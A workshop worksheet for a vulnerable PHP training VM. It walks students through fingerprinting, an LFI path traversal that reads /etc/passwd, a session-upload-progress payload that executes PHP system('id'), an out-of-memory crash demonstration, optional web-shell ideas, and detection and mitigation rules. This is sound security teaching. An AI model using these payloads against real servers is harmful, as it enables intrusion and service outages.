---
title: "SVR-PHP — Scenario"
weight: 50
chapter: false
description: "Student worksheet for PHP2Shell Workshop (CVE-2026-109618/19). Covers PHP fingerprinting, LFI, Session Upload Progress RCE (Chain A), OOM Crash (Chain B), Blue Team detection, and mitigation."
---

# Participant Worksheet — PHP2Shell Workshop / CVE-2026-109618 & CVE-2026-109619

| Lab Information | Details |
|---|---|
| **OVA File** | `SVR-PHP.ova` (Internal OVF name: `php2shell`) |
| **Download** | [Google Drive](https://drive.google.com/file/d/1lskJNuHVLYA7eHPI2dlTNzbKVdoUiMmL/view?usp=sharing) |
| **Target OS** | Debian 12 |
| **Simulated Organization** | PT Cakra Nusantara Digital (Fictional, Indonesia) |
| **Application Stack** | Apache 2.4 + **PHP 8.2.34 (custom build)** |
| **Participant Workstation** | Kali Linux / Attacker |
| **Difficulty Level** | Beginner – Intermediate |
| **Estimated Duration** | 2 – 3 Hours |
| **Evaluation Method** | Evidence-Based Structured Practical Assessment |
| **Network** | Bridged LAN (target IP provided by instructor) |

> **Authorization & Safety**
>
> Testing authorized only against the dedicated training VM `SVR-PHP.ova`. Scanning or testing other hosts, corporate networks, public IPs, or production systems is prohibited. Do not create persistence, modify OS accounts, delete logs, or attempt destructive payloads. This lab uses a **purpose-built vulnerable PHP 8.2.34 binary** for training; do not deploy or copy this binary to production environments.

---

## 1. Scenario Background

**PT Cakra Nusantara Digital** is a fictional technology company developing an internal document management and collaboration platform. The security team has requested evaluation of their staging platform running in an isolated lab environment.

The platform runs on **Apache 2.4 with a custom-compiled PHP 8.2.34** that contains specific vulnerabilities related to **Session Upload Progress** (CVE-2026-109618, CVE-2026-109619). Your task is to fingerprint the stack, validate the Local File Inclusion (LFI), understand the PHP configuration enabling exploitation, and demonstrate the **Chain A (RCE)** and **Chain B (OOM Crash)** exploitation paths in a controlled manner.

---

## 2. Application Endpoints

| URL | Description |
|-----|-------------|
| `http://<TARGET_IP>/` | Homepage (PT Cakra Nusantara Digital) |
| `http://<TARGET_IP>/info.php` | `phpinfo()` output — stack fingerprinting |
| `http://<TARGET_IP>/dokumen.php` | **LFI vector** — `page` parameter |
| `http://<TARGET_IP>/kontak.php` | Contact form (not vulnerable) |
| `http://<TARGET_IP>/lab/` | Lab directory (optional exploitation page) |

---

## 3. Exercise 1 — PHP & Apache Fingerprinting

**Objective:** Identify the exact PHP version, loaded modules, and critical `php.ini` settings.

### Procedure:
```bash
# Fetch phpinfo
curl -s http://<TARGET_IP>/info.php > info.html

# Extract key information
grep -i "php version\|apache\|server api\|session.upload_progress\|memory_limit\|expose_php\|allow_url_include" info.html
```

### Record:
| Item | Value |
|------|-------|
| PHP Version | |
| Server API | |
| `memory_limit` | |
| `expose_php` | |
| `session.upload_progress.enabled` | |
| `session.upload_progress.cleanup` | |
| `session.use_strict_mode` | |
| `session.use_only_cookies` | |
| `session.save_path` | |

### Questions:
1. Which PHP version is detected? Does it match CVE-2026-109618/19?
2. Which `php.ini` configuration supports *session upload progress* exploitation?

---

## 4. Exercise 2 — LFI Identification on `dokumen.php`

Test the `page` parameter on the `dokumen.php` endpoint:

```bash
curl -i --get --data-urlencode 'page=welcome.txt' "http://<TARGET_IP>/dokumen.php"
curl -i --get --data-urlencode 'page=../../../../etc/passwd' "http://<TARGET_IP>/dokumen.php"
```

**Note:** The `page` parameter reads local files without canonical path validation.

| Testing | `page` Payload | Result | LFI Evidence? |
|---|---|---|---|
| Normal | `welcome.txt` | | |
| Path Traversal | `../../../../etc/passwd` | | |

### Questions:
1. Does the response return the requested file contents?
2. Is this pure LFI (read-only) or is there code execution potential?

---

## 5. Exercise 3 — Session & Upload Progress Configuration Check

Check PHP session configuration via `info.php` or create a quick verification script:

**Key Configuration (must be active for Chain A):**

| `php.ini` Directive | Required Value |
|---|---|
| `session.upload_progress.enabled` | `On` |
| `session.upload_progress.cleanup` | `Off` |
| `session.use_strict_mode` | `0` |
| `session.use_only_cookies` | `0` |
| `session.save_handler` | `files` |
| `session.save_path` | `/var/lib/php/sessions` (writable by `www-data`) |

Ask Instructor: Is the session directory writable by `www-data`?

---

## 6. Exercise 4 — Chain A: Session Upload Progress → RCE (Lab Core)

This is a real exploitation chain reproduced in this lab.

**Principle:**

1. Send a `POST` multipart/form-data request with the `PHP_SESSION_UPLOAD_PROGRESS` field (default name: `session.upload_progress.name`).
2. PHP will create a session file in `session.save_path` named `sess_<SID>` containing upload progress structure **and the injected payload**.
3. Use LFI in `dokumen.php?page=` to include that session file → PHP code execution.

**Template Payload (Instructor provides complete script/automation):**

```bash
# Conceptual example — use the script provided by the instructor
SID="LAB-NAME-$(date +%s)"
curl -X POST \
  -H "Cookie: ***" \
  -F "PHP_SESSION_UPLOAD_PROGRESS=<?php system('id'); ?>" \
  -F "file=@/path/to/largefile.bin" \
  "http://<TARGET_IP>/dokumen.php?page=/var/lib/php/sessions/sess_$SID"
```

**Required Rules:**

- **SID must be unique per participant** (format: `LAB-<NAME>-<TIMESTAMP>`).
- **Only one RCE execution** per participant for demonstration.
- Record `id` or `whoami` command output as evidence.

**Expected Evidence:**

- `uid=33(www-data) gid=33(www-data) groups=33(www-data)` (or similar).
- **No reverse shell / outbound connection** due to egress block for `www-data`.

---

## 7. Exercise 5 — Optional: Persistence & Post-Exploitation (Not Required)

> **Only for advanced participants with explicit instructor permission.**

If Chain A succeeds, try:

- Writing a *web shell* to a writable directory (if any).
- Attempting *local privilege escalation* (kernel exploit, sudo misconfig, etc.) — **observation only, do not execute without permission**.

**Record:** Is *persistence* realistic given `www-data` control and egress block?

---

## 8. Exercise 6 — Blue Team Detection

Check the following detection rules (instructor sets up the detection environment):

### Suricata IDS

- Rule: Detect `PHP_SESSION_UPLOAD_PROGRESS` pattern in multipart request body.
- Rule: Detect repeated `../` in `page` parameter.

### Sigma Rules

- Rule: PHP session upload progress manipulation.
- Rule: LFI via `page` parameter with path traversal.

### ModSecurity / OpenResty WAF

- CRS rule: `REQUEST-930-APPLICATION-ATTACK-LFI`
- Custom rule: Block `PHP_SESSION_UPLOAD_PROGRESS` in multipart request body.
- Custom rule: Limit `page` parameter length, block `../`.

**Participant Task:**

1. Ask instructor to show *alert* triggered when you run Chain A.
2. Record: Rule name, *timestamp*, *source IP*, *destination*, *matched payload*.

---

## 9. Exercise 7 — Temporary Mitigation (`lab-mitigate.sh`)

Instructor runs (or requests you to run if you have `sudo` access on the VM):

```bash
# Activate mitigation (disable session upload progress)
sudo /usr/local/bin/lab-mitigate.sh on

# Verify php.ini
grep session.upload_progress.enabled /opt/php-8.2.34/lib/php.ini

# Re-test Chain A — should FAIL
# (Sessions no longer created with upload progress structure)

# Deactivate mitigation (restore vulnerable configuration)
sudo /usr/local/bin/lab-mitigate.sh off
```

**Record:**

| Status | `session.upload_progress.enabled` | Chain A Works? |
|---|---|---|
| Before mitigation | `On` | Yes / No |
| After `on` | `Off` | Yes / No (should be No) |
| After `off` | `On` | Yes / No |

---

## 10. Exercise 8 — OOM Crash Demo (Chain B) — **Only With Instructor Permission**

> **Warning:** Chain B triggers *Out-of-Memory* crash on PHP-FPM process. This is an **availability impact** demonstration. Run **only once** and **only after the instructor gives *written/verbal go-ahead***.

**Principle:** Memory manipulation via excessively large *upload progress* size or repeated iterations force PHP-FPM to exceed `memory_limit` (32M in this lab) and crash.

**Procedure:**

1. Instructor ensures `php8.2-fpm` is running normally.
2. Participant runs the OOM payload provided by instructor (once).
3. Observe: PHP-FPM crash/restart, error log records `Out of memory`, service temporarily unavailable.
4. Instructor runs `lab-reset.sh` or `systemctl restart php8.2-fpm` for recovery.

**Collected Evidence:**

- PHP-FPM error log (`/var/log/php8.2-fpm/error.log` or similar).
- `systemctl` status before/after.
- Service recovery time.

---

## 11. Participant Troubleshooting

| Symptom | Common Cause | Solution |
|---|---|---|
| Chain A does not execute (RCE fails) | SID not unique / *collision* | Use format `LAB-<NAME>-<TIMESTAMP>` |
| Chain A does not execute | `session.upload_progress.cleanup=On` | Confirm with instructor; lab must be `Off` |
| Chain A does not execute | `session.use_strict_mode=1` | Confirm with instructor; lab must be `0` |
| Chain A does not execute | `session.use_only_cookies=1` | Confirm with instructor; lab must be `0` |
| Chain A does not execute | Session directory not writable by `www-data` | `ls -ld /var/lib/php/sessions` → must be `1733` |
| LFI fails | Wrong path traversal depth (`../`) | Adjust depth; check absolute session path |
| No Suricata/Sigma alert | IDS not running / rules not loaded | Ask instructor to check detection service status |
| Egress block prevents *reverse shell* | **Lab feature** — not a bug | Use in-band RCE (command output in HTTP response) |
| OOM crash does not occur | `memory_limit` too high / wrong payload | Confirm `memory_limit=32M` in `php.ini`; use instructor's payload |

---

## 12. Participant Report Template

### A. Executive Summary

*(Summary from fingerprinting through RCE Chain A, Chain B OOM demonstration, detection, and mitigation.)*

### B. Security Findings Table

| ID | Finding | Technical Evidence | Impact | Risk Level | Remediation Recommendation |
|---|---|---|---|---|---|
| `F-01` | Vulnerable PHP version exposed | | | | |
| `F-02` | LFI in `dokumen.php?page=` | | | | |
| `F-03` | Session Upload Progress RCE (Chain A) | | | | |
| `F-04` | OOM Crash DoS (Chain B) | | | | |
| `F-05` | Unsafe PHP configuration | | | | |
| `F-06` | Lack of early detection/mitigation | | | | |

### C. Risk Discussion

1. Why does unsafe *session upload progress* become a powerful RCE vector?
2. What is the relationship between LFI and Chain A? Why must both be present?
3. How does `www-data` egress block limit *post-exploitation* impact?
4. Which mitigation is most effective: *patching*, `php.ini` hardening, WAF, or network segmentation?
5. How do detection rules (Suricata/Sigma/ModSecurity) complement each other?

---

## 13. Completion Checklist

- [ ] Exercise 1 — PHP & Apache version fingerprinting completed.
- [ ] Exercise 2 — LFI in `dokumen.php` validated.
- [ ] Exercise 3 — Session upload progress configuration verified.
- [ ] Exercise 4 — Chain A (RCE) executed **once** with unique SID.
- [ ] Exercise 5 — (Optional) Persistence evaluated.
- [ ] Exercise 6 — *Alert* from blue team recorded & analyzed.
- [ ] Exercise 7 — `lab-mitigate.sh on|off` mitigation verified.
- [ ] Exercise 8 — OOM Crash (Chain B) observed **once** with instructor permission.
- [ ] All evidence (logs, screenshots, command output) saved.
- [ ] Lab returned to *baseline* by instructor (`lab-reset.sh` / snapshot revert).
